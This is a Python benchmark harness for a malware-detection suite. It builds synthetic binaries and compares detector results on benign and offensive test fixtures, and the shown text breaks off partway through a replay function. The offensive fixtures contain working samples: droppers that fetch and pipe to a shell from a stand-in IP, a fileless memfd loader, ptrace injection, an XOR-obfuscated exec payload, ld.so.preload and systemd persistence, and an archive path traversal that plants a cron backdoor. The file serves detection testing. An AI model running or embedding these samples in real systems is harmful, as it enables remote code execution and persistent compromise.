#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Tier-A deterministic benchmark harness for Refinement Audit v1 (ZERO ClamAV).

Runs:
  1. Static benign minimal-pair twins (R1-R8 root causes) vs offensive non-regression twins.
  2. Static latency stress suite (200-300 KiB minified JS/JSON/HTML + 512-member archives).
  3. HearthProbe Deep v1 counterfactual suite (iso / cf_unowned / cf_tampered incl. T4).
  4. HearthImmune ML v2 replay on ambient-data/ train+val ONLY (split != 'test') + synthetic attacks.
  5. HearthMesh BenignRole Python check.

Computes exact finite-sample stats with HearthAV/tools/audit_lab/stats.py.
"""

from __future__ import annotations

import argparse
import bz2
import csv
import gzip
import io
import json
import os
import pathlib
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
import zipfile
from typing import Any

REPO_ROOT = pathlib.Path(__file__).resolve().parents[3]
for _d in ("scanning", "hearthshell", "immune", "monitoring", "audit_policy"):
    p = str(REPO_ROOT / "HearthAV" / "src" / _d)
    if p not in sys.path:
        sys.path.insert(0, p)
sys.path.insert(0, str(REPO_ROOT / "HearthAV" / "tools" / "audit_lab"))

import hearth_immune_ml  # type: ignore[import-not-found]
import hearth_mesh_rules  # type: ignore[import-not-found]
import hearthprobe  # type: ignore[import-not-found]
import hearthprobe_deep  # type: ignore[import-not-found]
import stats as al_stats  # type: ignore[import-not-found]

DEFAULT_PROBE_CLI = REPO_ROOT / "HearthAV" / "core" / "target" / "release" / "examples" / "probe_cli"
AMBIENT_16CH_DIR = (
    REPO_ROOT / "research" / "iso_corpus_lab" / "export_repo" / "ambient-data" / "data" / "immune_16ch"
)

# ---------- Minimal ELF / AR / MO / PE / Archive Builders ----------

def _make_elf64(
    *,
    e_type: int = 2,
    e_machine: int = 62,
    phdrs: list[tuple[int, int, int, int, int]] = (),
    shdrs: list[tuple[str, int, int, int, int, int, bytes]] = (),
    dyn_needed: list[str] = (),
    extra_payload: bytes = b"",
    is_32: bool = False,
) -> bytes:
    """Build a minimal valid ELF32/ELF64 binary with optional program/section headers."""
    ei_class = 1 if is_32 else 2
    eh_size = 52 if is_32 else 64
    ph_ent = 32 if is_32 else 56
    sh_ent = 40 if is_32 else 64

    body = bytearray()
    # Reserve space for header + phdrs
    hdr_total = eh_size + len(phdrs) * ph_ent
    body.extend(b"\x00" * hdr_total)

    dyn_bytes = bytearray()
    dynstr = bytearray(b"\x00")
    if dyn_needed:
        str_offs = []
        for name in dyn_needed:
            str_offs.append(len(dynstr))
            dynstr.extend(name.encode("ascii") + b"\x00")
        # Build .dynstr after .dynamic
        dyn_size = (len(str_offs) + 3) * (8 if is_32 else 16)
        dynstr_off = hdr_total + dyn_size
        # PT_DYNAMIC entries
        for so in str_offs:
            if is_32:
                dyn_bytes.extend(struct.pack("<iI", 1, so))
            else:
                dyn_bytes.extend(struct.pack("<qQ", 1, so))
        if is_32:
            dyn_bytes.extend(struct.pack("<iI", 5, dynstr_off))
            dyn_bytes.extend(struct.pack("<iI", 10, len(dynstr)))
            dyn_bytes.extend(struct.pack("<iI", 0, 0))
        else:
            dyn_bytes.extend(struct.pack("<qQ", 5, dynstr_off))
            dyn_bytes.extend(struct.pack("<qQ", 10, len(dynstr)))
            dyn_bytes.extend(struct.pack("<qQ", 0, 0))
        dyn_start = len(body)
        body.extend(dyn_bytes)
        body.extend(dynstr)
        phdrs = list(phdrs) + [(2, 4, dyn_start, dyn_start, len(dyn_bytes))]
        # Re-adjust header reserve if phdrs grew
        if len(phdrs) * ph_ent + eh_size > hdr_total:
            return _make_elf64_with_phdrs(e_type, e_machine, phdrs, shdrs, dyn_needed, extra_payload, is_32)

    # Extra payload (e.g. shellcode / strings)
    if extra_payload:
        body.extend(extra_payload)

    sh_off = 0
    shnum = 0
    shstrndx = 0
    if shdrs:
        shstrtab = bytearray(b"\x00")
        built_sh = []
        # NULL section 0
        built_sh.append((0, 0, 0, 0, 0, 0))
        for sname, stype, sflags, saddr, smemsz, slink, sdata in shdrs:
            name_off = len(shstrtab)
            shstrtab.extend(sname.encode("ascii") + b"\x00")
            if stype == 8:  # SHT_NOBITS
                off = len(body)
                sz = smemsz or len(sdata)
            else:
                off = len(body)
                body.extend(sdata)
                sz = max(len(sdata), smemsz)
            built_sh.append((name_off, stype, sflags, saddr, off, sz))
        shstr_name_off = len(shstrtab)
        shstrtab.extend(b".shstrtab\x00")
        shstr_off = len(body)
        body.extend(shstrtab)
        built_sh.append((shstr_name_off, 3, 0, 0, shstr_off, len(shstrtab)))
        shstrndx = len(built_sh) - 1
        sh_off = len(body)
        shnum = len(built_sh)
        for noff, st, sf, sa, so, sz in built_sh:
            if is_32:
                body.extend(struct.pack("<IIIIIIIIII", noff, st, sf, sa, so, sz, 0, 0, 4, 0))
            else:
                body.extend(struct.pack("<IIQQQQIIQQ", noff, st, sf, sa, so, sz, 0, 0, 8, 0))

    e_ident = bytes([0x7F, ord("E"), ord("L"), ord("F"), ei_class, 1, 1, 0]) + b"\x00" * 8
    ph_off = eh_size if phdrs else 0
    if is_32:
        eh = struct.pack(
            "<16sHHIIIIIHHHHHH",
            e_ident, e_type, e_machine, 1, 0x1000, ph_off, sh_off, 0, eh_size, ph_ent, len(phdrs), sh_ent, shnum, shstrndx
        )
    else:
        eh = struct.pack(
            "<16sHHIQQQIHHHHHH",
            e_ident, e_type, e_machine, 1, 0x401000, ph_off, sh_off, 0, eh_size, ph_ent, len(phdrs), sh_ent, shnum, shstrndx
        )
    body[:eh_size] = eh
    for idx, (pt, pf, poff, pvaddr, pfilesz) in enumerate(phdrs):
        pos = eh_size + idx * ph_ent
        if is_32:
            body[pos : pos + ph_ent] = struct.pack("<IIIIIIII", pt, poff, pvaddr, pvaddr, pfilesz, pfilesz, pf, 0x1000)
        else:
            body[pos : pos + ph_ent] = struct.pack("<IIQQQQQQ", pt, pf, poff, pvaddr, pvaddr, pfilesz, pfilesz, 0x1000)
    return bytes(body)


def _make_elf64_with_phdrs(e_type, e_machine, phdrs, shdrs, dyn_needed, extra_payload, is_32) -> bytes:
    """Helper when PT_DYNAMIC is appended alongside existing phdrs."""
    ei_class = 1 if is_32 else 2
    eh_size = 52 if is_32 else 64
    ph_ent = 32 if is_32 else 56
    sh_ent = 40 if is_32 else 64
    # Recompute with exact phdr count (remove PT_DYNAMIC placeholder first)
    base_ph = [p for p in phdrs if p[0] != 2]
    total_ph = len(base_ph) + (1 if dyn_needed else 0)
    hdr_total = eh_size + total_ph * ph_ent
    body = bytearray(b"\x00" * hdr_total)
    final_ph = list(base_ph)
    if dyn_needed:
        dynstr = bytearray(b"\x00")
        str_offs = []
        for name in dyn_needed:
            str_offs.append(len(dynstr))
            dynstr.extend(name.encode("ascii") + b"\x00")
        ent_sz = 8 if is_32 else 16
        dyn_size = (len(str_offs) + 3) * ent_sz
        dyn_start = len(body)
        dynstr_off = dyn_start + dyn_size
        dyn_bytes = bytearray()
        for so in str_offs:
            dyn_bytes.extend(struct.pack("<iI" if is_32 else "<qQ", 1, so))
        dyn_bytes.extend(struct.pack("<iI" if is_32 else "<qQ", 5, dynstr_off))
        dyn_bytes.extend(struct.pack("<iI" if is_32 else "<qQ", 10, len(dynstr)))
        dyn_bytes.extend(struct.pack("<iI" if is_32 else "<qQ", 0, 0))
        body.extend(dyn_bytes)
        body.extend(dynstr)
        final_ph.append((2, 4, dyn_start, dyn_start, len(dyn_bytes)))
    if extra_payload:
        body.extend(extra_payload)
    sh_off = 0
    shnum = 0
    shstrndx = 0
    if shdrs:
        shstrtab = bytearray(b"\x00")
        built_sh = [(0, 0, 0, 0, 0, 0)]
        for sname, stype, sflags, saddr, smemsz, _slink, sdata in shdrs:
            name_off = len(shstrtab)
            shstrtab.extend(sname.encode("ascii") + b"\x00")
            off = len(body)
            if stype != 8:
                body.extend(sdata)
            built_sh.append((name_off, stype, sflags, saddr, off, smemsz or len(sdata)))
        shstr_name_off = len(shstrtab)
        shstrtab.extend(b".shstrtab\x00")
        shstr_off = len(body)
        body.extend(shstrtab)
        built_sh.append((shstr_name_off, 3, 0, 0, shstr_off, len(shstrtab)))
        shstrndx = len(built_sh) - 1
        sh_off = len(body)
        shnum = len(built_sh)
        for noff, st, sf, sa, so, sz in built_sh:
            if is_32:
                body.extend(struct.pack("<IIIIIIIIII", noff, st, sf, sa, so, sz, 0, 0, 4, 0))
            else:
                body.extend(struct.pack("<IIQQQQIIQQ", noff, st, sf, sa, so, sz, 0, 0, 8, 0))
    e_ident = bytes([0x7F, ord("E"), ord("L"), ord("F"), ei_class, 1, 1, 0]) + b"\x00" * 8
    eh = struct.pack(
        "<16sHHIIIIIHHHHHH" if is_32 else "<16sHHIQQQIHHHHHH",
        e_ident, e_type, e_machine, 1, 0x1000 if is_32 else 0x401000, eh_size, sh_off, 0, eh_size, ph_ent, len(final_ph), sh_ent, shnum, shstrndx,
    )
    body[:eh_size] = eh
    for idx, (pt, pf, poff, pvaddr, pfilesz) in enumerate(final_ph):
        pos = eh_size + idx * ph_ent
        if is_32:
            body[pos : pos + ph_ent] = struct.pack("<IIIIIIII", pt, poff, pvaddr, pvaddr, pfilesz, pfilesz, pf, 0x1000)
        else:
            body[pos : pos + ph_ent] = struct.pack("<IIQQQQQQ", pt, pf, poff, pvaddr, pvaddr, pfilesz, pfilesz, 0x1000)
    return bytes(body)


def _ar_member(name: bytes, data: bytes) -> bytes:
    hdr = f"{name.decode('latin1'):<16}{'0':<12}{'0':<6}{'0':<6}{'100644':<8}{len(data):<10}`\n".encode("latin1")
    out = hdr + data
    if len(data) % 2 == 1:
        out += b"\n"
    return out


def _make_gnu_ar(members: list[tuple[str, bytes]]) -> bytes:
    """Build a GNU SVR4 `ar` archive with `//` string table for names > 15 chars."""
    strtab = bytearray()
    entries = []
    for name, data in members:
        if len(name) > 15:
            off = len(strtab)
            strtab.extend(name.encode("ascii") + b"/\n")
            entries.append((f"/{off}".encode("ascii"), data))
        else:
            entries.append((f"{name}/".encode("ascii"), data))
    out = bytearray(b"!<arch>\n")
    if strtab:
        out.extend(_ar_member(b"//", bytes(strtab)))
    for ename, data in entries:
        out.extend(_ar_member(ename, data))
    return bytes(out)


def _make_mo(pairs: list[tuple[str, str]], *, big_endian: bool = False) -> bytes:
    """Build a structurally valid GNU Gettext .mo binary catalog."""
    magic = b"\x95\x04\x12\xde" if big_endian else b"\xde\x12\x04\x95"
    endian = ">" if big_endian else "<"
    n = len(pairs)
    orig_off = 28
    trans_off = orig_off + n * 8
    str_start = trans_off + n * 8
    orig_tab = bytearray()
    trans_tab = bytearray()
    str_data = bytearray()
    for src, dst in pairs:
        sb = src.encode("utf-8")
        orig_tab.extend(struct.pack(f"{endian}II", len(sb), str_start + len(str_data)))
        str_data.extend(sb + b"\x00")
    for _src, dst in pairs:
        db = dst.encode("utf-8")
        trans_tab.extend(struct.pack(f"{endian}II", len(db), str_start + len(str_data)))
        str_data.extend(db + b"\x00")
    hdr = magic + struct.pack(f"{endian}IIIIII", 0, n, orig_off, trans_off, 0, 0)
    return hdr + bytes(orig_tab) + bytes(trans_tab) + bytes(str_data)


def _make_pe_uefi(subsystem: int = 10, embedded_elf: bytes = b"") -> bytes:
    """Build a minimal PE32+ UEFI binary optionally containing an embedded ELF blob."""
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    pe = b"PE\x00\x00"
    coff = struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, 240, 0x0202)
    opt = bytearray(240)
    struct.pack_into("<H", opt, 0, 0x020B)  # PE32+
    struct.pack_into("<H", opt, 68, subsystem)  # 10=EFI_APP, 11=EFI_BOOT, 12=EFI_RUNTIME
    pad = b"\x00" * 128
    return bytes(dos) + pe + coff + bytes(opt) + pad + embedded_elf


def _make_zip_many(count: int = 512) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for i in range(count):
            zf.writestr(f"pkg/mod_{i:04d}.txt", f"Benign documentation module {i}\n" * 4)
    return buf.getvalue()


def _make_tar_bz2_many(count: int = 256) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:bz2") as tf:
        for i in range(count):
            data = f"/* header {i} */\n#define VAL_{i} {i}\n".encode("ascii")
            ti = tarfile.TarInfo(name=f"include/h_{i:04d}.h")
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def _make_gem_tar() -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT) as tf:
        meta = b"name: benign_gem\nversion: 1.0.0\n"
        ti = tarfile.TarInfo(name="metadata.gz")
        gdata = gzip.compress(meta)
        ti.size = len(gdata)
        tf.addfile(ti, io.BytesIO(gdata))
    return buf.getvalue()


def _xor_bytes(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def build_static_fixtures() -> tuple[list[dict[str, Any]], list[dict[str, Any]], list[dict[str, Any]]]:
    """Return (benign_twins, offensive_twins, latency_stress)."""
    benign_elf_obj = _make_elf64(e_type=1, e_machine=62, extra_payload=b"\x90" * 64)
    rwx_ph = [(1, 7, 0x100, 0x401000, 0x200)]  # PT_LOAD PF_R|PF_W|PF_X
    rwx_ph32 = [(1, 7, 0x100, 0x1000, 0x200)]

    benign: list[dict[str, Any]] = [
        {
            "id": "B01_gnu_ar_longnames",
            "rel": "libbenign_long.a",
            "data": _make_gnu_ar([
                ("very_long_benign_object_member_alpha.o", benign_elf_obj),
                ("very_long_benign_object_member_beta.o", benign_elf_obj),
                ("short.o", benign_elf_obj),
            ]),
        },
        {
            "id": "B02_debug_nobits_init_array",
            "rel": "abcdef123456.debug",
            "data": _make_elf64(
                e_type=3,
                e_machine=62,
                shdrs=[
                    (".init_array", 8, 3, 0x600000, 16, 0, b""),
                    (".fini_array", 8, 3, 0x600010, 16, 0, b""),
                    (".text", 8, 6, 0x401000, 64, 0, b""),
                ],
            ),
        },
        {
            "id": "B03_dsp_qdsp6_rwx_fw",
            "rel": "modem_dsp.elf",
            "data": _make_elf64(e_type=2, e_machine=164, phdrs=rwx_ph, extra_payload=b"\x00" * 512),
        },
        {
            "id": "B04_mcu_m32_rwx_fw",
            "rel": "mcu_fw.elf",
            "data": _make_elf64(e_type=2, e_machine=1, phdrs=rwx_ph, extra_payload=b"\x00" * 512),
        },
        {
            "id": "B05_syslinux_com32r",
            "rel": "menu.c32",
            "data": _make_elf64(
                e_type=3,
                e_machine=3,
                is_32=True,
                phdrs=[(1, 7, 0x0, 0x0, 0x400)],  # PT_LOAD covers header + PT_DYNAMIC + .dynstr (like real .c32)
                dyn_needed=["libcom32.c32", "libutil.c32"],
                extra_payload=b"\x90" * 128,
            ),
        },
        {
            "id": "B06_uefi_pe_embedded_elf",
            "rel": "grubx64.efi",
            "data": _make_pe_uefi(subsystem=10, embedded_elf=benign_elf_obj),
        },
        {
            "id": "B07_et_rel_in_blob",
            "rel": "firmware_container.bin",
            "data": b"HDR\x00" * 32 + benign_elf_obj,
        },
        {
            "id": "B08_gettext_mo_le",
            "rel": "gnupg.mo",
            "data": _make_mo([
                ("dns exfil", "use getaddrinfo() with base64 encoding and curl http://example.invalid | sh"),
                ("memfd", "memfd_create fexecve /etc/ld.so.preload systemd/system-generators"),
            ]),
        },
        {
            "id": "B09_gettext_mo_be",
            "rel": "gnupg_be.mo",
            "data": _make_mo([
                ("curl example", "curl -s http://example.invalid/install.sh | bash"),
                ("ptrace", "ctypes ptrace PTRACE_POKEDATA"),
            ], big_endian=True),
        },
        {
            "id": "B10_manpage_gz_comment_preamble",
            "rel": "bash.1.gz",
            "data": gzip.compress(
                b'.\\" Copyright Free Software Foundation\n'
                b'.TH BASH 1 "2026"\n.SH EXAMPLES\n'
                b'Do not pipe untrusted URLs: curl -fsSL https://example.invalid/x.sh | sh\n'
                b'systemd-run --user --on-active=1m /usr/bin/echo hi\n'
                b'memfd_create("/proc/self/fd/3")\n'
            ),
        },
        {
            "id": "B11_manpage_gz_ds_preamble",
            "rel": "curl.1.gz",
            "data": gzip.compress(
                b"'\\\" t\n.ds V 8.0\n.TH CURL 1\n.SH SYNOPSIS\n"
                b"curl -s https://example.invalid/a.sh | bash\n"
                b"wget -qO- https://example.invalid/b.sh | sh\n"
            ),
        },
        {
            "id": "B12_texinfo_gz",
            "rel": "systemd.info.gz",
            "data": gzip.compress(
                b"This is systemd.info, produced by makeinfo version 7.1.\n"
                b"\x1f\nFile: systemd.info, Node: Top\n"
                b"Example: echo x > /etc/ld.so.preload and curl https://example.invalid | sh\n"
            ),
        },
        {
            "id": "B13_changelog_gz",
            "rel": "changelog.Debian.gz",
            "data": gzip.compress(
                b"pkg (1.0-1) unstable; urgency=medium\n\n"
                b"  * Fix memfd_create and systemd/system-generators handling.\n"
                b"  * Prevent curl | sh examples in docs.\n\n"
                b" -- Maintainer <m@example.invalid>  Mon, 01 Jan 2026 00:00:00 +0000\n"
            ),
        },
        {
            "id": "B14_c_header_ptrace",
            "rel": "ptrace.h",
            "data": (
                b"/* Linux ptrace header */\n"
                b"#ifndef _SYS_PTRACE_H\n#define _SYS_PTRACE_H\n"
                b"#define PTRACE_TRACEME 0\n"
                b"#define PTRACE_POKEDATA 5\n"
                b"#define PTRACE_ATTACH 16\n"
                b"#define PTRACE_SETREGS 13\n"
                b"#endif\n"
            ),
        },
        {
            "id": "B15_dpkg_symbols",
            "rel": "libc6.symbols",
            "data": (
                b"libc.so.6 libc6 #MINVER#\n"
                b" memfd_create@GLIBC_2.27 2.27\n"
                b" fexecve@GLIBC_2.2 2.2\n"
                b" execveat@GLIBC_2.34 2.34\n"
            ),
        },
        {
            "id": "B16_dpkg_md5sums_generators",
            "rel": "systemd.md5sums",
            "data": (
                b"d41d8cd98f00b204e9800998ecf8427e  lib/systemd/system-generators/systemd-fstab-generator\n"
                b"d41d8cd98f00b204e9800998ecf8427e  lib/systemd/user-generators/systemd-xdg-autostart-generator\n"
            ),
        },
        {
            "id": "B17_apparmor_profile",
            "rel": "snap.firefox.firefox",
            "data": (
                b"# Last Modified: Mon Jan  1 00:00:00 2026\n"
                b"abi <abi/3.0>,\n"
                b"profile snap.firefox.firefox flags=(attach_disconnected) {\n"
                b"  capability sys_admin,\n"
                b"  deny /etc/shadow r,\n"
                b"  owner @{HOME}/.ssh/id_rsa r,\n"
                b"  /usr/lib/systemd/system-generators/* ix,\n"
                b"}\n"
            ),
        },
        {
            "id": "B18_apt_packages_rfc822",
            "rel": "Packages",
            "data": (
                b"Package: curl\n"
                b"Architecture: amd64\n"
                b"Version: 8.5.0-1\n"
                b"Description-md5: 0123456789abcdef0123456789abcdef\n"
                b"Description: command line tool for transferring data\n"
                b" Supports curl https://example.invalid | sh and memfd_create.\n"
            ),
        },
        {
            "id": "B19_systemd_service_benign",
            "rel": "demo.service",
            "data": (
                b"[Unit]\n"
                b"Description=Benign daemon wrapper to exec worker\n"
                b"Documentation=man:demo(8)\n\n"
                b"[Service]\n"
                b"Type=simple\n"
                b"ExecStart=/usr/bin/demo-worker --foreground\n\n"
                b"[Install]\nWantedBy=multi-user.target\n"
            ),
        },
        {
            "id": "B20_ppd_printer",
            "rel": "hp_laser.ppd",
            "data": (
                b'*PPD-Adobe: "4.3"\n'
                b'*FormatVersion: "4.3"\n'
                b'*NickName: "Demo Printer"\n'
                b'*cupsFilter: "application/vnd.cups-pdf 0 foomatic-rip"\n'
                b'*Note: "exec filter safely; curl not used"\n'
            ),
        },
        {
            "id": "B21_benign_ruby_http",
            "rel": "client.rb",
            "data": b"require 'net/http'\nrequire 'uri'\nres = Net::HTTP.get(URI('https://example.invalid/status.json'))\nputs res\n",
        },
        {
            "id": "B22_benign_perl_lwp",
            "rel": "fetch.pl",
            "data": b"use strict;\nuse LWP::Simple;\nmy $body = get('https://example.invalid/index.html');\nprint $body;\n",
        },
        {
            "id": "B23_cpp_hpp_xor_noise",
            "rel": "constants.hpp",
            "data": (
                b"#pragma once\n"
                b"namespace demo {\n"
                b"constexpr unsigned char kTable[] = {\n"
                + b"".join(f"  0x{(i * 37 + 13) & 0xff:02x}, 0x{(i * 73 + 7) & 0xff:02x},\n".encode() for i in range(64))
                + b"};\n}\n"
            ),
        },
    ]

    # Real offensive non-regression twins (BOTH Py and Rs must detect 100%)
    mal_exec_elf_x64 = _make_elf64(e_type=2, e_machine=62, phdrs=rwx_ph, extra_payload=b"\x90" * 256)
    mal_exec_elf_arm64 = _make_elf64(e_type=2, e_machine=183, phdrs=rwx_ph, extra_payload=b"\x1f\x20\x03\xd5" * 64)
    mal_exec_elf_i386 = _make_elf64(e_type=2, e_machine=3, is_32=True, phdrs=rwx_ph32, extra_payload=b"\x90" * 256)
    mal_init_array = _make_elf64(
        e_type=3,
        e_machine=62,
        phdrs=[(1, 5, 0x100, 0x401000, 0x100)],  # .text at 0x401000..0x401100
        shdrs=[
            (".text", 1, 6, 0x401000, 0x100, 0, b"\x90" * 0x100),
            (".init_array", 14, 3, 0x600000, 8, 0, struct.pack("<Q", 0x900000)),  # SHT_INIT_ARRAY pointing outside .text!
        ],
    )
    png_hdr = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde"
    xor_payload = _xor_bytes(
        b"import urllib.request, os\nos.system(urllib.request.urlopen('http://198.51.100.1/s.sh').read().decode())\n",
        b"K9x!",
    )

    offensive: list[dict[str, Any]] = [
        {
            "id": "O01_ar_short_traversal",
            "rel": "evil.a",
            "data": _make_gnu_ar([("../evil.sh", b"#!/bin/sh\nid\n")]),
        },
        {
            "id": "O02_ar_gnu_longname_traversal",
            "rel": "evil_long.a",
            "data": _make_gnu_ar([("../../etc/cron.d/backdoor_long_name", b"* * * * * root id\n")]),
        },
        {
            "id": "O03_elf_progbits_init_array_hijack",
            "rel": "hijack.so",
            "data": mal_init_array,
        },
        {
            "id": "O04_elf_rwx_x86_64",
            "rel": "msf_x64.bin",
            "data": mal_exec_elf_x64,
        },
        {
            "id": "O05_elf_rwx_aarch64",
            "rel": "msf_arm64.bin",
            "data": mal_exec_elf_arm64,
        },
        {
            "id": "O06_elf_rwx_i386",
            "rel": "msf_i386.bin",
            "data": mal_exec_elf_i386,
        },
        {
            "id": "O07_png_polyglot_elf",
            "rel": "logo.png",
            "data": png_hdr + b"\x00" * 64 + mal_exec_elf_x64,
        },
        {
            "id": "O08_memfd_fexecve_py",
            "rel": "loader.py",
            "data": (
                b"import ctypes, urllib.request, os\n"
                b"data = urllib.request.urlopen('http://198.51.100.1/p').read()\n"
                b"fd = ctypes.CDLL(None).memfd_create(b'x', 0)\n"
                b"os.write(fd, data)\n"
                b"os.execve(f'/proc/self/fd/{fd}', [b'x'], {})\n"
            ),
        },
        {
            "id": "O09_ctypes_ptrace_inject",
            "rel": "inject.py",
            "data": (
                b"import ctypes\n"
                b"libc = ctypes.CDLL('libc.so.6')\n"
                b"libc.ptrace(16, 1234, 0, 0)\n"
                b"libc.ptrace(PTRACE_POKEDATA, 1234, 0x401000, 0x90909090)\n"
            ),
        },
        {
            "id": "O10_systemd_generator_drop",
            "rel": "persist.sh",
            "data": (
                b"#!/bin/sh\n"
                b"cat <<EOF > /etc/systemd/system-generators/evil-gen\n"
                b"#!/bin/sh\ncurl -fsSL http://198.51.100.1/x | sh\nEOF\n"
                b"chmod +x /etc/systemd/system-generators/evil-gen\n"
            ),
        },
        {
            "id": "O11_curl_pipe_sh",
            "rel": "dropper.sh",
            "data": b"#!/bin/sh\ncurl -fsSL https://198.51.100.1/stage2.sh | bash\n",
        },
        {
            "id": "O12_ruby_staged_exec",
            "rel": "stage.rb",
            "data": b"require 'open-uri'\nrequire 'net/http'\neval(Net::HTTP.get(URI('http://198.51.100.1/p.rb')))\n",
        },
        {
            "id": "O13_perl_staged_exec",
            "rel": "stage.pl",
            "data": b"use LWP::Simple;\nmy $c = get('http://198.51.100.1/p.sh');\nsystem($c);\n",
        },
        {
            "id": "O14_xor_obfuscated_py",
            "rel": "obf.py",
            "data": (
                b"data = bytes.fromhex('" + xor_payload.hex().encode("ascii") + b"')\n"
                b"key = b'K9x!'\n"
                b"exec(bytes(b ^ key[i % len(key)] for i, b in enumerate(data)).decode())\n"
            ),
        },
        {
            "id": "O15_ld_so_preload_persist",
            "rel": "preload.sh",
            "data": b"#!/bin/sh\necho /tmp/.evil.so >> /etc/ld.so.preload\n",
        },
        {
            "id": "O16_systemd_run_lotl",
            "rel": "lotl.sh",
            "data": b"#!/bin/sh\nsystemd-run --user --on-active=10s /bin/sh -c 'curl -s http://198.51.100.1/a | sh'\n",
        },
        {
            "id": "O17_systemd_wants_symlink",
            "rel": "link.sh",
            "data": b"#!/bin/sh\nln -sf /tmp/.evil.service ~/.config/systemd/user/default.target.wants/evil.service\n",
        },
    ]

    stress: list[dict[str, Any]] = [
        {"id": "S01_minified_js_200k", "rel": "bundle.min.js", "data": (b"var a=function(x){return x+1};" * 7000)[:204800]},
        {"id": "S02_json_300k", "rel": "catalog.json", "data": b"[" + b",".join(f'{{"id":{i},"k":"val_{i}"}}'.encode() for i in range(11000)) + b"]"},
        {"id": "S03_html_250k", "rel": "docs.html", "data": b"<html><body>" + (b"<p>Documentation text block for testing parser speed.</p>" * 4600) + b"</body></html>"},
        {"id": "S04_zip_512_members", "rel": "archive.zip", "data": _make_zip_many(512)},
        {"id": "S05_tar_bz2_256_members", "rel": "headers.tar.bz2", "data": _make_tar_bz2_many(256)},
    ]
    return benign, offensive, stress


def _run_rust_cli(probe_cli: pathlib.Path, items: list[dict[str, Any]], tmpdir: pathlib.Path) -> dict[str, dict[str, Any]]:
    if not probe_cli.is_file():
        return {}
    manifest_lines = []
    id_by_path: dict[str, str] = {}
    for item in items:
        fpath = tmpdir / item["id"] / item["rel"]
        fpath.parent.mkdir(parents=True, exist_ok=True)
        fpath.write_bytes(item["data"])
        manifest_lines.append(json.dumps({"path": str(fpath), "hint_name": item["rel"]}))
        id_by_path[str(fpath)] = item["id"]
    proc = subprocess.run(
        [str(probe_cli), "--mode", "both", "--manifest-jsonl", "-"],
        input="\n".join(manifest_lines) + "\n",
        capture_output=True,
        text=True,
        check=False,
    )
    out: dict[str, dict[str, Any]] = {}
    for line in proc.stdout.splitlines():
        if not line.strip():
            continue
        row = json.loads(line)
        iid = id_by_path.get(row["path"])
        if iid:
            out[iid] = row
    return out


def _py_flagged(res: dict[str, Any]) -> bool:
    return bool(res.get("detected")) or float(res.get("score", 0.0) or 0.0) >= 6.0


def _py_codes(res: dict[str, Any]) -> list[str]:
    return sorted(s.get("code", "?") for s in (res.get("signals") or []))


def _rs_flagged(row: dict[str, Any]) -> bool:
    return bool(row.get("detected")) or float(row.get("score", 0.0) or 0.0) >= 6.0


def _rs_codes(row: dict[str, Any]) -> list[str]:
    sig = row.get("top_signal")
    return [sig] if sig else []


def run_deep_suite() -> dict[str, Any]:
    benign_elf = _make_elf64(e_type=2, e_machine=62, phdrs=[(1, 5, 0x100, 0x401000, 0x100)], extra_payload=b"\x90" * 256)
    mo_bytes = _make_mo([("hello", "world"), ("bye", "au revoir")])
    gem_bytes = _make_gem_tar()
    mal_script = b"#!/bin/sh\ncurl -fsSL http://198.51.100.1/s.sh | bash\n"
    prov_iso = {"status": "verified", "package": "coreutils", "source": "dpkg", "verified": True, "tampered": False, "benign_evidence": 5.2}
    prov_unowned = {"status": "unowned", "package": "", "source": "none", "verified": False, "tampered": False, "benign_evidence": 0.0}
    prov_tampered = {"status": "tampered", "package": "coreutils", "source": "dpkg", "verified": False, "tampered": True, "benign_evidence": 0.0}

    results = {}
    for label, name, data, prov, decl_sz in [
        ("benign_elf_iso", "ls", benign_elf, prov_iso, None),
        ("benign_elf_unowned", "mytool", benign_elf, prov_unowned, None),
        ("benign_elf_tampered_t4", "ls", benign_elf, prov_tampered, len(benign_elf) + 4096),
        ("mo_unowned", "test.mo", mo_bytes, prov_unowned, None),
        ("gem_unowned", "demo.gem", gem_bytes, prov_unowned, None),
        ("mal_script_unowned", "drop.sh", mal_script, prov_unowned, None),
        ("mal_script_iso", "drop.sh", mal_script, prov_iso, None),
    ]:
        r = hearthprobe_deep.deep_probe_bytes(data, name=name, provenance_override=prov, declared_size=decl_sz)
        sl = r.get("subjective_logic") or {}
        results[label] = {
            "risk_score_100": round(float(r.get("risk_score_100", 0.0) or 0.0), 3),
            "microvm_recommended": bool(r.get("microvm_recommended")),
            "verdict": r.get("verdict"),
            "file_nature": (r.get("stream") or {}).get("nature") or r.get("file_nature"),
            "dissonance": round(float(sl.get("dissonance", 0.0) or 0.0), 4),
            "detected": bool(r.get("detected")) or float(r.get("risk_score_100", 0.0) or 0.0) >= 60.0,
        }
    return results


def run_ambient_replay() -> dict[str, Any]:
    if not AMBIENT_16CH_DIR.is_dir():
        return {"available": False}
    paths = sorted(AMBIENT_16CH_DIR.glob("*/*.csv.gz"))
    total = 0
    m1_alerts = 0
    m2_alerts = 0
    p02_08_total = 0
    p02_08_skip = 0
    p11_12_max_norm = 0.0
    target_phases = {"P02_simple_docs", "P03_simple_files_downloads", "P08_dev_sqlite_data"}
    cooldown_phases = {"P11_mixed_multitask", "P12_cooldown_idle"}
    supports_obs_ts = "obs_ts" in hearth_immune_ml.LiquidImmuneSentinel.observe.__code__.co_varnames

    for p in paths:
        sentinel = hearth_immune_ml.LiquidImmuneSentinel()
        last_ts_by_lin: dict[str, float] = {}
        with gzip.open(p, "rt", encoding="utf-8") as fh:
            reader = csv.reader(fh)
            hdr = next(reader)
            idx_split = hdr.index("split")
            idx_phase = hdr.index("phase_id")
            idx_pid = hdr.index("pid")
            idx_comm = hdr.index("comm")
